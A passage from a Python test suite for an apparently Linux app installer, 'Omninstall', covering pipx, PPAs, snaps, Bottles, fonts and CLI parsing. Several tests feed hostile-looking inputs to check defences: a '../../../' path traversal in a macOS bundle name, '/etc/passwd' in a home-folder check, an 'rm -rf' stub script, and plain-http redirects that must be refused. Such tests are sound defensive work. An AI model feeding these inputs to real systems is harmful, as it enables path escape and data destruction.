install) case "$3" in *mala*) rm -r "$v"; exit 1;; esac; mkdir -p "$v"; echo nueva > "$v/pyvenv.cfg";;
uninstall) [ ! -e "$v/atascada" ] && rm -r "$v";;
esac""")
        put = lambda kind: self.does(linux.pipx_steps({"name": "x", "path": f"/x/Mi_Cosa-1.2-py3-none-{kind}.whl", "version": ""}))
        venv.mkdir(parents=True)
        (venv / "pyvenv.cfg").write_text("la de antes")
        (venv / "enlace").symlink_to("pyvenv.cfg")
        job = put("mala")
        self.assertEqual((job.state, (venv / "pyvenv.cfg").read_text(), (venv / "enlace").is_symlink()), ("failed", "la de antes", True))
        self.assertEqual(put("any").state, "done")
        e = core.Registry.all()["pipx.mi-cosa"]
        self.assertEqual(e["version"], "1.2")                                         # although «pipx list» ended in error
        (venv / "atascada").write_text("")
        self.assertEqual((self.does(linux.uninstall(e)).state, len(core.Registry.all())), ("failed", 1))
        # and with pipx itself gone, its folders and commands go all the same; nobody else's do
        cmds = self.d / "órdenes"
        cmds.mkdir()
        (cmds / "cosa").symlink_to(venv / "bin/cosa")
        (cmds / "otra").symlink_to(venvs / "mi-cosa-2/bin/otra")
        self.swap(linux, which=lambda *a: None, BIN=cmds, pipx_venv=lambda n: venvs / n)
        job = self.does(linux.uninstall(e))
        self.assertEqual((job.state, venv.exists(), [p.name for p in cmds.iterdir()], core.Registry.all()), ("done", False, ["otra"], {}), job.error)

    def test_todo_tipo_de_app_tiene_nombre(self):
        """Darling's and Waydroid's apps showed an empty label."""
        js = (ROOT / "ui/app.js").read_text("utf-8")
        kinds = {k for f in (ROOT / "backend").glob("*.py") for k in re.findall(r'\bkind="([a-z-]+)"', f.read_text("utf-8"))}
        self.assertGreater(len(kinds), 20)
        tables = re.findall(r"\bkind: \{(.*?)\}", js, re.S)
        self.assertEqual(len(tables), 2)
        for table in tables:
            self.assertEqual(kinds - set(re.findall(r'"?([a-z-]+)"?: "', table)), set())

    def test_consultas_a_apt_que_se_repiten(self):
        """Every card asked apt the same again. The answer is kept while apt's lists are the same."""
        import system
        asked, lists = [], self.d / "lists"
        lists.write_text("")
        self.swap(system, APT_STATE=(str(lists), "/no/existe"), _asked={}, out=lambda argv, *a, **k: asked.append(argv[-1]) or "  Candidate: 1.0")
        pm = system.PM("apt")
        self.assertEqual([pm.has("podman"), pm.has("podman"), pm.has("vlc"), asked], [True, True, True, ["podman", "vlc"]])
        os.utime(lists, ns=(1, 1))
        pm.has("podman")
        self.assertEqual(asked, ["podman", "vlc", "podman"])

    def test_programa_de_python(self):
        """A .whl was installed with pipx and forgotten: Omninstall neither listed it nor removed it."""
        import linux
        state = self.d / "pipx.json"
        venvs = json.dumps({"venvs": {"mi-cosa": {"metadata": {"main_package": {"apps": ["cosa"], "package_version": "1.2"}}}}})
        self.programs(cosa="", pipx=f"""s={shlex.quote(str(state))}
case "$1" in
list) cat "$s" 2>/dev/null || echo '{{"venvs": {{}}}}';;
install) echo '{venvs}' > "$s"; case "$3" in *mala*) exit 1;; esac;;
uninstall) rm "$s";;
esac""")
        job = self.does(linux.pipx_steps({"name": "x", "path": "/x/Mi_Cosa-1.2-py3-none-any.whl", "version": ""}))
        self.assertEqual(job.state, "done", job.error)
        e = core.Registry.all()["pipx.mi-cosa"]
        self.assertEqual((e["name"], e["version"], e["launch"], e["terminal"]), ("mi-cosa", "1.2", [str(self.d / "bin/cosa")], True))
        self.assertIn(e["kind"], uninstaller.KINDS)
        job = self.does(linux.uninstall(e))
        self.assertEqual((job.state, state.exists(), core.Registry.all()), ("done", False, {}), job.error)
        job = self.does(linux.pipx_steps({"name": "x", "path": "/x/Mi_Cosa-1.2-py3-none-mala.whl", "version": ""}))
        self.assertEqual((job.state, state.exists(), core.Registry.all()), ("failed", False, {}))

    def test_ppa_que_no_sirve_se_va(self):
        """A PPA with nothing for this version stayed on the PC, and every later update complained about it."""
        said = self.d / "dicho"
        self.programs(add_apt_repository=f'echo "$@" >> {shlex.quote(str(said))}; case "$*" in *malo*) exit 1;; esac', apt_get='printf "%s\\n" "$FALLO"; [ -z "$FALLO" ]')
        for ppa, wrong, code, removed in (
                ("ppa:uno/dos", "", 0, False), ("ppa:uno/dos", "E: The repository 'https://ppa.launchpadcontent.net/uno/dos/ubuntu noble Release' does not have a Release file.", 1, True),
                ("ppa:uno/dos", "W: Failed to fetch https://ppa.launchpadcontent.net/uno/dos/ubuntu/dists/noble/InRelease  Could not resolve", 1, True),
                ("ppa:uno/dos", "E: The repository 'https://otro.example/uno/dosmil noble Release' does not have a Release file.", 0, False), ("ppa:uno/malo", "", 1, False)):
            for had in (False, True):                                                 # one that was already there never goes
                said.write_text("")
                (self.d / "sources.list.d").mkdir(exist_ok=True)
                (self.d / "sources.list.d/dos.sources").write_text("URIs: https://ppa.launchpadcontent.net/uno/dos/ubuntu/\n" if had else "URIs: https://ppa.launchpadcontent.net/uno/dosmil/ubuntu/\n")
                r = subprocess.run(["/bin/sh", "-c", links.PPA_ADD, "sh", ppa], env=dict(os.environ, FALLO=wrong, APT=str(self.d)), stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
                self.assertEqual((r.returncode, "--remove" in said.read_text()), (code, removed and not had), (ppa, wrong, r.stdout))

    def test_redireccion_308(self):
        """Python before 3.11 takes a 308 for an error. It is followed, and still never to an unencrypted address."""
        import email.message
        import urllib.request
        go = core.OnlyHttps()
        go.parent = unittest.mock.Mock(open=lambda new, timeout=None: new.full_url)
        for to, ok in (("https://b.example/y", True), ("http://b.example/y", False)):
            req, head = urllib.request.Request("https://a.example/x"), email.message.Message()
            req.timeout, head["Location"] = 5, to
            f = lambda: go.http_error_308(req, unittest.mock.Mock(), 308, "x", head)   # noqa: E731
            self.assertEqual(f(), to) if ok else self.fails(f)

    # --- the command line: nothing is guessed
    def terminal(self, *args):
        """(exit code, what it said, [(command, arguments)…])."""
        cli, ran = load_cli(), []
        for k in ("install", "search", "list", "remove", "update", "clean", "doctor", "setup", "gui"):
            self.swap(cli, **{"cmd_" + k: lambda a=None, k=k: ran.append((k, a))})
        with unittest.mock.patch.object(sys, "argv", ["omninstall", *args]), contextlib.redirect_stdout(io.StringIO()) as o, contextlib.redirect_stderr(io.StringIO()) as e:
            code = cli.main()
        return code or 0, o.getvalue() + e.getvalue(), ran

    def test_orden_mal_escrita_no_hace_nada(self):
        """«omninstall remove vlc --dry-run» removed it for real: the option was ignored."""
        for args in (("remove", "vlc", "--dry-run"), ("install", "vlc", "-y"), ("clean", "todo"), ("update", "vlc"), ("list", "--al"), ("remove", "vlc", "--route=x"), ("install",), ("remove",), ("search",), ("--instal",), ("setup", "--Remove")):
            code, said, ran = self.terminal(*args)
            self.assertEqual((code, ran), (1, []), args)
            self.assertIn("✗", said)
        for args in (("remove", "vlc", "--help"), ("install", "-h"), ("--help",), ("help",)):
            code, said, ran = self.terminal(*args)
            self.assertEqual((code, ran), (0, []), args)
            self.assertIn("omninstall install", said)
        for args in (("remove", "vlc", "--yes", "--keep"), ("install", "visual", "studio", "code", "--route=apt"), ("list", "--all"), ("clean", "--yes"), ("setup", "--remove", "--yes"), ("update",)):
            self.assertEqual(self.terminal(*args), (0, "", [(args[0], list(args[1:]))]))
        self.assertEqual(self.terminal("/x/a.deb")[2], [("gui", "/x/a.deb")])
        self.assertEqual(self.terminal()[2], [("gui", None)])

    def test_terminal_solo_instala_lo_que_se_llama_asi(self):
        """«omninstall install notepad» installed the first thing that looked like it."""
        cli = load_cli()
        found = [{"name": n, "refs": [r], "sources": ["apt"], "summary": core.T("x", "x")} for n, r in (("Notepad++", "flatpak:org.np.pp"), ("7-Zip", "apt:7zip"), ("Visual Studio Code", "flatpak:com.visualstudio.code"))]
        self.swap(store, search=lambda q: {"results": found}, routes_for=lambda refs, name: refs)
        with contextlib.redirect_stdout(io.StringIO()) as said:
            self.fails(cli.routes_for, "notepad")
        self.assertIn("Notepad++", said.getvalue())              # what there is, to choose from
        with contextlib.redirect_stdout(io.StringIO()):
            for word, name in (("7zip", "7-Zip"), ("notepad++", "Notepad++"), ("visual studio code", "Visual Studio Code"), ("com.visualstudio.code", "Visual Studio Code")):
                self.assertEqual(cli.routes_for(word)[0], name)
        asked = []
        self.swap(cli, routes_for=lambda t, yes: asked.append(t) or ("x", []))
        self.fails(cli.cmd_install, ["visual", "studio", "code"])
        self.assertEqual(asked, ["visual studio code"])
        self.fails(cli.cmd_install, ["./a.deb", "./b.deb"])
        self.assertEqual(len(asked), 1)

    def test_abrir_un_archivo_que_no_se_puede(self):
        """Opened from the file manager, nobody saw why nothing happened: the window says it."""
        import urllib.error
        cli, got = load_cli(), []
        f = self.d / "raro & co.deb"
        f.write_bytes(b"x")

        def api(info, method, path, body=None, timeout=None):
            if path == "/api/ticket":
                return {"ticket": "T"}
            raise urllib.error.HTTPError("x", 400, "x", {}, io.BytesIO(json.dumps({"error": core.T("Está dañado <b>.", "It is damaged <b>.")}).encode()))
        self.swap(cli, ensure_server=lambda: {"port": 1}, api=api, window=got.append)
        with contextlib.redirect_stdout(io.StringIO()):
            cli.cmd_gui(str(f))
        self.assertEqual(len(got), 1)
        frag = dict(x.split("=", 1) for x in got[0].split("#", 1)[1].split("&"))
        self.assertEqual(set(frag), {"k", "e"})
        self.assertRegex(frag["e"], r"^raro%20%26%20co\.deb%3A%20.*%3Cb%3E\.$")

    def test_abrir_varios_archivos_a_la_vez(self):
        """Several files chosen in the file manager: only the first one opened, without a word. And the words of a search go together."""
        cli, got = load_cli(), []
        two = [str(self.d / "a.deb"), str(self.d / "b.deb")]
        for f in two:
            Path(f).write_bytes(b"x")
        self.swap(cli, cmd_gui=got.append)
        for args in (two, two[:1], ["visual", "studio", "code"]):
            self.swap(sys, argv=["omninstall", *args])
            self.assertEqual(cli.main(), 0)
        self.assertEqual(got, [*two, two[0], "visual studio code"])

    def test_elegir_un_archivo_con_nombre_raro(self):
        """The system's file chooser gives the name as it is on the disk, which may not be UTF-8; and «[1]» is part of a name, not a pattern."""
        self.programs(zenity="printf '/x/a\\361o.deb\\n'")
        self.assertEqual(server.pick_file(), "/x/a\udcf1o.deb")
        (self.d / "Descargas/web").mkdir(parents=True)
        f = self.d / "Descargas/web/app[1].deb"
        f.write_bytes(b"123")
        (self.d / "Descargas/web/app1.deb").write_bytes(b"456")
        self.swap(server, HOME=self.d)
        self.assertEqual(server.find_local("app[1].deb", 3), f)
        self.assertIsNone(server.find_local("*.deb", 3))

    # --- P37: whole journeys, from the search to the removal, in every distro
    def distro(self, name, *where, **more):
        """That package manager, in these modules."""
        pm = system.PM(name)
        for k, v in more.items():
            setattr(pm, k, v)
        for m in where:
            self.swap(m, pm=lambda: pm)
        return pm

    def test_paquete_quitado_desde_fuera(self):
        """An app removed with apt stayed on «My apps» for ever: apt had nothing to remove, and that was an error."""
        e = {"id": "native.cosa", "name": "Cosa", "kind": "native", "pkg": "cosa"}
        have = {"otra"}
        self.distro("apt", uninstaller, linux, installed=lambda p: p in have)
        self.swap(uninstaller, installed_packages=lambda: have, pkg_info=lambda p: {}, simulate=lambda p, *a: (["cosa"] if "cosa" in have else [], True), leftovers=lambda *a: [])
        self.swap(uninstaller, inventory=lambda *a: {"omninstall": uninstaller.omninstall_items(core.Registry.all(), []), "pc": []})
        set_registry({"native.cosa": e})
        pv = uninstaller.preview("omninstall:native.cosa")
        self.assertEqual((pv["blocked"], pv["removes"], pv["commands"]), (None, [], []))
        have.add("cosa")                                                               # still here: apt removes it, as always
        pv = uninstaller.preview("omninstall:native.cosa")
        self.assertEqual((pv["blocked"], pv["removes"]), (None, ["cosa"]))
        self.assertIn("purge", pv["commands"][0])
        have.remove("cosa")
        job = self.does(linux.uninstall(e))
        self.assertEqual((job.state, core.Registry.all()), ("done", {}), job.error)
        have.clear()                                                                   # no answer is not «it is gone»
        self.assertFalse(uninstaller.gone("cosa"))
        have.add("vim-enhanced")
        self.distro("dnf", uninstaller, installed=lambda p: False)
        for says, gone in (("vim-enhanced-9.1\n", False), ("", True)):
            self.swap(uninstaller, out=lambda *a, **k: says)
            self.assertEqual(uninstaller.gone("vim"), gone)

    def test_la_tienda_quita_lo_que_instalo_omninstall(self):
        """Removed from the store as a loose package, its entry stayed on «My apps»."""
        inv = {"omninstall": [{"id": "omninstall:native.vlc", "name": "VLC", "kind": "native"}], "pc": [{"id": "pkg:gimp", "name": "GIMP", "kind": "pkg"}]}
        self.swap(uninstaller, _cache={"at": 0, "data": inv}, _have={}, installed_packages=lambda: {"vlc", "gimp"})
        got = uninstaller.mark([{"name": "a", "refs": ["native:vlc"]}, {"name": "b", "refs": ["native:gimp"]}, {"name": "c", "refs": ["native:no"]}], wait=False)
        self.assertEqual([r["have"] for r in got], ["omninstall:native.vlc", "pkg:gimp", None])

    def test_paquetes_instalados_en_cada_distro(self):
        for f in ("var/lib/eopkg/package/nano-8.2-190", "var/lib/eopkg/package/libreoffice-common-24.8-200", "var/db/pkg/app-editors/nano-8.2-r1", "var/db/pkg/www-client/firefox-bin-128.0"):
            (self.d / f).mkdir(parents=True)
        self.swap(uninstaller, Path=lambda p: self.d / str(p).lstrip("/"))
        for name, says, want in (("apk", "musl\nvlc-qt\n", {"musl", "vlc-qt"}), ("xbps", "ii vlc-3.0.21_1      Player\nii xorg-server-21.1.13_2 X\n", {"vlc", "xorg-server"}),
                                 ("eopkg", "", {"nano", "libreoffice-common"}), ("emerge", "", {"nano", "app-editors/nano", "firefox-bin", "www-client/firefox-bin"}), ("nix", "", set())):
            self.distro(name, uninstaller)
            self.swap(uninstaller, out=lambda *a, **k: says)
            self.assertEqual(uninstaller.installed_packages(), want, name)

    def test_no_saber_no_es_estar_al_dia(self):
        """A failure of the package manager, or one that cannot say what is new, was shown as «everything is up to date»."""
        import upkeep
        for name, script, want in (
                ("dnf", {"dnf": "echo 'vlc.x86_64 3.1 updates'; exit 100"}, ["vlc"]), ("dnf", {"dnf": "exit 0"}, []), ("dnf", {"dnf": "exit 1"}, None),
                ("zypper", {"zypper": "echo 'v | Repo | vlc | 1 | 2 | x86_64'; exit 106"}, ["vlc"]), ("zypper", {"zypper": "exit 6"}, None),
                ("pacman", {"checkupdates": "exit 2"}, []), ("pacman", {"checkupdates": "echo 'vlc 1 -> 2'"}, ["vlc"]), ("pacman", {"checkupdates": "exit 1"}, None),
                ("apt", {"apt": "exit 100"}, None), ("apk", {"apk": "exit 1"}, None), ("xbps", {"xbps_install": "exit 1"}, None),
                ("rpm-ostree", {}, None), ("transactional", {}, None), ("eopkg", {}, None), ("emerge", {}, None), ("nix", {}, None)):
            self.programs(**script)
            self.assertEqual(system.PM(name).updates(), want, (name, script))
        self.swap(upkeep, which=lambda *a: None)
        for says, seen in ((None, ([], True)), ([], ([], False)), (["vlc"], (["vlc"], False))):
            self.distro("dnf", upkeep, updates=lambda: says)
            d = upkeep.updates()
            self.assertEqual(((d["system"], d["unknown"]), d["total"]), (seen, len(seen[0]) + len(d["flatpak"]) + len(d["snap"])))

    def test_zypper_avisa_y_no_es_un_error(self):
        """zypper ends in 102 or 107 when it is done and has something to say: it was taken for a failure half way."""
        import upkeep
        pm = self.distro("zypper", uninstaller, linux, upkeep)
        self.assertIn(102, pm.ok)
        self.assertEqual(uninstaller.uninstall_steps({"kind": "pkg", "group": "pc", "pkg": "vlc", "name": "VLC"}, [])[0].ok, pm.ok)
        self.assertEqual(system.PM("apt").ok, (0,))

    def test_carpeta_personal_por_un_enlace(self):
        """On Fedora Silverblue /home is a link to /var/home: Omninstall did not know its own folder."""
        real, link = self.d / "var/home", self.d / "home"
        (real / "ana").mkdir(parents=True)
        link.symlink_to(real)
        self.swap(uninstaller, HOME=link / "ana")
        for p, inside in ((real / "ana/x", True), (link / "ana/x", True), (link / "ana", False), (real / "ana", False), (real / "ana2/x", False), (Path("/etc/passwd"), False)):
            self.assertEqual(uninstaller.inside_home(p), inside, p)

    def test_un_acceso_directo_no_pisa_la_app(self):
        """«firefox.desktop» took the place of Firefox on the list: removing the shortcut left the app for ever."""
        app = {"id": "firefox", "name": "Firefox", "kind": "archive", "paths": []}
        card = {"name": "Firefox", "extra": {"argv": ["/bin/true"]}}
        set_registry({"firefox": app})
        self.assertEqual(self.does(linux.desktop_steps(card)).state, "done")
        now = core.Registry.all()
        self.assertEqual((now["firefox"], now["desktop.firefox"]["launch"]), (app, ["/bin/true"]))
        set_registry({"firefox": dict(app, kind="desktop")})                           # one of those made before is still the same one
        self.assertEqual(self.does(linux.desktop_steps(card)).state, "done")
        self.assertEqual(list(core.Registry.all()), ["firefox"])

    def test_un_acceso_directo_de_terminal(self):
        """The launcher of a terminal program lost its «Terminal=true»: opening it showed nothing. And its icon and its place in the menu."""
        f = self.d / "Monitor.desktop"
        f.write_text("[Desktop Entry]\nType=Application\nName=Monitor\nExec=/bin/true\nTerminal=true\nIcon=utilities-system-monitor\nCategories=System;Monitor;\n")
        job = self.does(linux.desktop_steps(inspector.inspect(str(f))))
        e = core.Registry.all()["desktop.monitor"]
        menu = Path(e["paths"][0]).read_text()
        self.assertEqual((job.state, e["terminal"]), ("done", True))
        for line in ("Terminal=true", "Icon=utilities-system-monitor", "Categories=System;Monitor;"):
            self.assertIn(line + "\n", menu)

    def test_diagnostico_de_un_snap(self):
        """/snap/bin/firefox is a link to /usr/bin/snap: Omninstall said «package snapd» and offered to remove it, and with it every Snap."""
        from unittest import mock
        with tempfile.TemporaryDirectory() as d:
            real, links = os.path.realpath, {"/snap/bin/firefox": "/usr/bin/snap", "/snap/bin/npm": "node.npm"}
            self.swap(diagnoser, HOME=Path(d), which=lambda n: "/snap/bin/" + n, pm=lambda: types.SimpleNamespace(name="apt", owner=lambda p: "snapd" if p == "/usr/bin/snap" else ""))
            with mock.patch.object(os.path, "realpath", lambda p, **k: "/usr/bin/snap" if str(p).startswith("/snap/") else real(p, **k)), \
                    mock.patch.object(os.path, "islink", lambda p: p in links), mock.patch.object(os, "readlink", links.get):
                r, alias = diagnoser.diagnose("firefox"), diagnoser.diagnose("npm")
        self.assertEqual((r["remove"], r["remove_cmd"]), ({"kind": "snap", "ref": "firefox"}, "snap remove --purge firefox"))
        self.assertEqual(alias["remove"], {"kind": "snap", "ref": "node"})
        self.swap(uninstaller, inventory=lambda: {"omninstall": [], "pc": []}, which=lambda n: "/usr/bin/snap", out=lambda a, *b, **k: "Name  Version" if a[-1] == "node" else "")
        self.assertEqual(uninstaller.find("snap:node")["snap"], "node")   # a Snap for the terminal, with no menu entry
        with self.assertRaises(core.OmninstallError):
            uninstaller.find("snap:nope")

    def test_diagnostico_nombre_del_paquete(self):
        """The command and its package are not called the same: «cargo uninstall rg» removes nothing, it is «ripgrep»."""
        with tempfile.TemporaryDirectory() as d:
            d = Path(d)
            self.swap(diagnoser, HOME=d, pm=lambda: types.SimpleNamespace(name="apt", owner=lambda p: ""))
            for path, want in ((".cargo/bin/rg", "cargo uninstall ripgrep"), (".local/share/pipx/venvs/yt-dlp-x/bin/yt", "pipx uninstall yt-dlp-x"),
                               ("n/lib/node_modules/@angular/cli/bin/ng.js", "npm uninstall -g @angular/cli")):
                f = d / path
                f.parent.mkdir(parents=True)
                f.write_text("x")
                self.swap(diagnoser, which=lambda n, f=f: str(f))
                if "cargo" in path:
                    (d / ".cargo/.crates.toml").write_text('[v1]\n"bat 0.24.0 (registry+https://x)" = ["bat"]\n"ripgrep 14.1.0 (registry+https://x)" = ["rg"]\n')
                self.assertEqual(diagnoser.diagnose(f.name.split(".")[0])["remove_cmd"], want)

    def test_diagnostico_con_espacios(self):
        """The order to delete a program of «My apps/» was «rm …/My apps/x»: copied to a terminal, it deleted something else."""
        for name in ("Mis apps/un visor", "Mis apps/Un Visor.AppImage", "go/bin/un visor"):
            f = self.d / name
            f.parent.mkdir(parents=True, exist_ok=True)
            f.write_bytes(b"\x7fELF")
            self.swap(diagnoser, HOME=self.d, which=lambda n: str(f), pm=lambda: types.SimpleNamespace(owner=lambda p: ""))
            r = diagnoser.diagnose("visor")
            self.assertEqual(shlex.split(r["remove_cmd"]), ["rm", str(f)], r)

    def test_el_programa_de_una_app_de_mac(self):
        """«Sublime Text.app» has several programs inside and opened the first by name: crash_handler."""
        app = self.d / "Sublime Text.app"
        (app / "Contents/MacOS").mkdir(parents=True)
        for n in ("crash_handler", "plugin_host", "sublime_text"):
            (app / "Contents/MacOS" / n).write_bytes(b"x")
        self.assertEqual(apple.mac_program(app).name, "crash_handler")   # nothing says which one: the first
        plist = app / "Contents/Info.plist"
        for said, opens in (("sublime_text", "sublime_text"), ("../../../otra", "crash_handler")):
            plist.write_bytes(plistlib.dumps({"CFBundleExecutable": said}))
            self.assertEqual(apple.mac_program(app).name, opens)
        plist.write_bytes(b"<?xml roto")
        self.assertEqual(apple.mac_program(app).name, "crash_handler")

    def test_tipo_de_letra_con_otras_mayusculas(self):
        """«Roboto» and then «roboto»: one entry and two folders, and the first was never removed."""
        self.swap(linux, FONTS=self.d / "fuentes", which=lambda *a: None)
        (self.d / "a.ttf").write_bytes(b"x")
        for name in ("Roboto", "roboto", "ROBOTO"):
            job = self.does(linux.font_steps({"name": name, "file": "a.ttf", "path": str(self.d / "a.ttf"), "kind": "font"}))
            self.assertEqual(job.state, "done", job.error)
        self.assertEqual([len(list((self.d / "fuentes").iterdir())), list(core.Registry.all())], [1, ["font.roboto"]])
        old = self.d / "fuentes/Lato"                                                  # one from an older version keeps its folder
        old.mkdir()
        set_registry({"font.lato": {"id": "font.lato", "name": "Lato", "kind": "font", "folder": str(old)}})
        self.assertEqual(self.does(linux.font_steps({"name": "lato", "file": "a.ttf", "path": str(self.d / "a.ttf"), "kind": "font"})).state, "done")
        self.assertEqual((core.Registry.all()["font.lato"]["folder"], (old / "a.ttf").exists(), (self.d / "fuentes/lato").exists()), (str(old), True, False))

    def test_nada_que_no_sirva_en_un_arm(self):
        """On an ARM PC it recommended Bottles (only for Intel and AMD) and offered apps that Flathub does not have for it."""
        import windows
        self.swap(linux, ARCH="aarch64")
        for says, why in (({"arches": ["x86_64"]}, True), ({"arches": ["x86_64", "aarch64"]}, False), ({}, False), ([], False)):
            self.swap(linux, fetch_json=lambda *a, **k: says)
            self.assertEqual(bool(linux.flatpak_route("org.a.B", "B").why), why, says)
        def down(*a, **k):
            raise core.OmninstallError("sin red", "no network")
        self.swap(linux, fetch_json=down)
        self.assertIsNone(linux.no_flatpak("org.a.B"))
        self.swap(linux, ARCH="riscv64")
        self.assertIn("riscv64", linux.no_flatpak("org.a.B")["es"])
        self.swap(linux, ARCH="x86_64")                                                # here nobody is asked: it answers at once
        self.assertIsNone(linux.no_flatpak("org.a.B"))
        self.swap(windows, ARCH="aarch64")
        self.assertNotIn("Bottles", windows.why_no_wine()["es"])
        make_pe(self.d / "Notas-setup.exe")
        res = windows.routes(inspector.inspect(str(self.d / "Notas-setup.exe")))
        self.assertTrue(next(r for r in res if r.id == "bottles").why)

    def test_apk_de_fdroid_para_este_procesador(self):
        """F-Droid suggests the last build, which is that of one processor: the wrong one was installed on the others."""
        row = '<li class="package-version"><div class="package-version-header"><b>Version %s</b> (%d) - </div><p class="package-nativecode">%s</p></li>\n'
        page = "".join(row % (v, c, "".join(f'<code class="package-nativecode">{a}</code>' for a in abis)) for v, c, abis in (
            ("3.6", 8, ["x86_64"]), ("3.6", 6, ["arm64-v8a"]), ("3.6", 5, ["armeabi-v7a"]), ("3.5", 4, ["arm64-v8a"]), ("3.4", 2, []), ("3.3", 1, ["armeabi-v7a", "arm64-v8a", "x86_64"])))
        self.swap(store, fetch=lambda *a, **k: page.encode())
        for code, abi, want in ((8, "x86_64", 8), (8, "arm64-v8a", 6), (6, "x86_64", 8), (4, "x86_64", 4), (2, "x86_64", 2), (1, "arm64-v8a", 1), (99, "x86_64", 99)):
            self.assertEqual(store.fdroid_code("org.a", code, abi), want, (code, abi))
        def down(*a, **k):
            raise core.OmninstallError("sin red", "no network")
        self.swap(store, fetch=down)
        self.assertEqual(store.fdroid_code("org.a", 8, "arm64-v8a"), 8)

    def test_la_botella_se_va_con_la_app(self):
        """Removing an app from Bottles left its whole Windows behind without a word. Another one with the same name is not touched."""
        import windows
        home = self.d / "casa"
        there = home / ".var/app/bottles"
        self.swap(windows, BOTTLE_HOME=there, flatpak_ready=lambda: [])
        self.swap(uninstaller, HOME=home)
        (there / "Notas").mkdir(parents=True)                                          # yours, made in Bottles
        ctx = Runs()
        run, made = ctx.run, []

        def go(argv, **k):
            if "new" in argv:
                made.append(there / argv[argv.index("--bottle-name") + 1])
                made[-1].mkdir()
            return run(argv, **k)
        ctx.run = go
        card = {"name": "Notas", "version": "1", "path": "/x/notas.exe"}
        def put():
            steps = windows.bottles_steps(card)
            steps[1].fn(ctx)
            steps[-1].fn(ctx)
            return core.Registry.all()["bottles.notas"]
        self.assertEqual((put()["folder"], core.Registry.all()["bottles.notas"]["launch"][-1]), ("Notas-2", "Notas-2"))   # Bottles runs by name: with yours, it would go inside yours
        self.assertIn("Notas-2", windows.bottles_steps(card)[2].argv)
        self.assertEqual((put()["folder"], len(made)), ("Notas-2", 1))                 # again: in the same one
        job = self.does(windows.uninstall(put()))
        self.assertEqual((job.state, [p.name for p in there.iterdir()], core.Registry.all()), ("done", ["Notas"], {}), job.error)
        self.assertTrue((home / ".local/share/Trash/files/Notas-2").is_dir())       # it may hold documents: it can be restored
        put()
        ctx.undo[-1]()                                                                 # cancelled: only the new one goes
        self.assertEqual([p.name for p in there.iterdir()], ["Notas"])
        job = self.does(windows.uninstall({"id": "bottles.notas", "name": "Notas", "kind": "bottles", "bottle": "Notas"}))   # one from an older version: it says so
        self.assertIn("sigue en Bottles", job.result["message"]["es"])
        self.assertTrue((there / "Notas").is_dir())

    def test_los_snaps_salen_en_mis_apps(self):
        """What was installed with Snap was not on «My apps», and could not be removed from there."""
        home = self.d / "snapd"
        (home / "snaps").mkdir(parents=True)
        (home / "desktop/applications").mkdir(parents=True)
        self.swap(linux, SNAPD=home)
        for i, f in enumerate(("viejo_x3.snap", "notas-pro_x1.snap", "spotify_81.snap")):
            (home / "snaps" / f).write_text("")
            os.utime(home / "snaps" / f, (i, i))
        (home / "desktop/applications/spotify_spotify.desktop").write_text("")
        (home / "desktop/applications/notas-pro_ventana.desktop").write_text("")
        linux.snap_register("spotify", "Spotify").fn(Ctx())
        linux.snap_register(None, "Notas Pro").fn(Ctx())                                # from a file: the last one that snapd keeps
        reg = core.Registry.all()
        self.assertEqual({k: (e["name"], e["kind"], e["launch"]) for k, e in reg.items()},
                         {"snap.spotify": ("Spotify", "snap", ["snap", "run", "spotify"]), "snap.notas-pro": ("Notas Pro", "snap", ["snap", "run", "notas-pro.ventana"])})
        sn = [uninstaller.item("pc", "snap:spotify", "Spotify", "snap", "1.2", core.T("Música", "Music"), snap="spotify")]
        mine = {x["id"]: x for x in uninstaller.omninstall_items(reg, [], sn)}
        self.assertEqual((mine["omninstall:snap.spotify"]["version"], mine["omninstall:snap.notas-pro"]["snap"]), ("1.2", "notas-pro"))
        self.programs(snap="echo 'Name Version'; echo 'spotify 1.2'")
        steps = linux.uninstall(reg["snap.spotify"])
        self.assertEqual(steps[0].root, [["snap", "remove", "--purge", "spotify"]])
        self.assertEqual(len(linux.uninstall(reg["snap.notas-pro"])), 1)                # removed from outside: only its entry
        self.programs(snap="exit 1")
        self.assertEqual(len(linux.uninstall(reg["snap.notas-pro"])), 2)                # snapd does not answer: it is not «gone»

    def test_los_datos_de_un_snap_son_de_quien_lo_usa(self):
        """P53: Snap deletes ~/snap/<app> for ever. The window offered to send it to the Trash, or to keep it, and it was already gone."""
        me, data = self.d / "yo", self.d / "yo/snap/firefox"
        (data / "common").mkdir(parents=True)
        (data / "common/marcadores").write_text("mios")
        kept = lambda: (data / "common/marcadores").is_file() and [p.name for p in data.parent.iterdir()]   # noqa: E731
        with unittest.mock.patch.object(linux, "HOME", me), unittest.mock.patch.object(uninstaller, "HOME", me), unittest.mock.patch.object(uninstaller, "inside_home", lambda p: True), \
                unittest.mock.patch.object(linux, "as_root", lambda cmds, term=False: cmds[0]):
            steps = uninstaller.uninstall_steps({"kind": "snap", "group": "pc", "snap": "firefox", "name": "Firefox"}, [])
            self.assertEqual(steps[0].preview(), "# snap remove --purge firefox")
            for script, state in (("exit 1", "failed"), (f"rm -rf '{data}'", "done"), (f"mkdir -p '{data}/nuevo'", "done")):   # the last one: it was open
                self.programs(snap=script)
                j = core.Job(core.T("x", "x"), steps)
                j.execute()
                self.assertEqual((j.state, kept()), (state, ["firefox"]), (script, j.error))
            self.assertTrue((me / ".local/share/Trash/files/firefox/nuevo").is_dir())
            shutil.rmtree(data)
            j = core.Job(core.T("x", "x"), steps)                              # one that never kept anything
            j.execute()
            self.assertEqual(j.state, "done", j.error)

    def test_archivos_de_github_que_no_son_para_ti(self):
        s = links.score_asset
        for n in ("app-freebsd-amd64.tar.gz", "app-openbsd-x86_64.zip", "app-illumos-x86_64.tar.gz", "app-x86_64-pc-windows-msvc.tar.gz", "app-win64.tar.xz", "app-x86_64-linux-android.tar.gz", "app-android-x64.zip"):
            self.assertIsNone(s(n), n)
        self.assertEqual(s("app-x86_64-pc-windows-msvc.zip")[1], "windows")
        self.assertEqual(s("app-win-x64.7z")[1], "windows")
        self.assertNotEqual((s("darwinia-linux-x86_64.tar.gz") or (0, "x"))[1], "windows")
        self.assertEqual(s("app-android-universal.apk")[1], "android")
        if system.ARCH == "x86_64":
            for n in ("app-linux-arm.tar.gz", "app-linux-armv6.tar.gz", "app_1.0_armhf.deb", "app-linux-arm64.deb"):
                self.assertIsNone(s(n), n)
            for n in ("charm-linux-x86_64.tar.gz", "alarm_1.0_amd64.deb", "farmhouse-1.0.AppImage"):
                self.assertIsNotNone(s(n), n)

    def test_enlace_a_una_version_concreta(self):
        """A link to version 1.0 of a program installed the last one."""
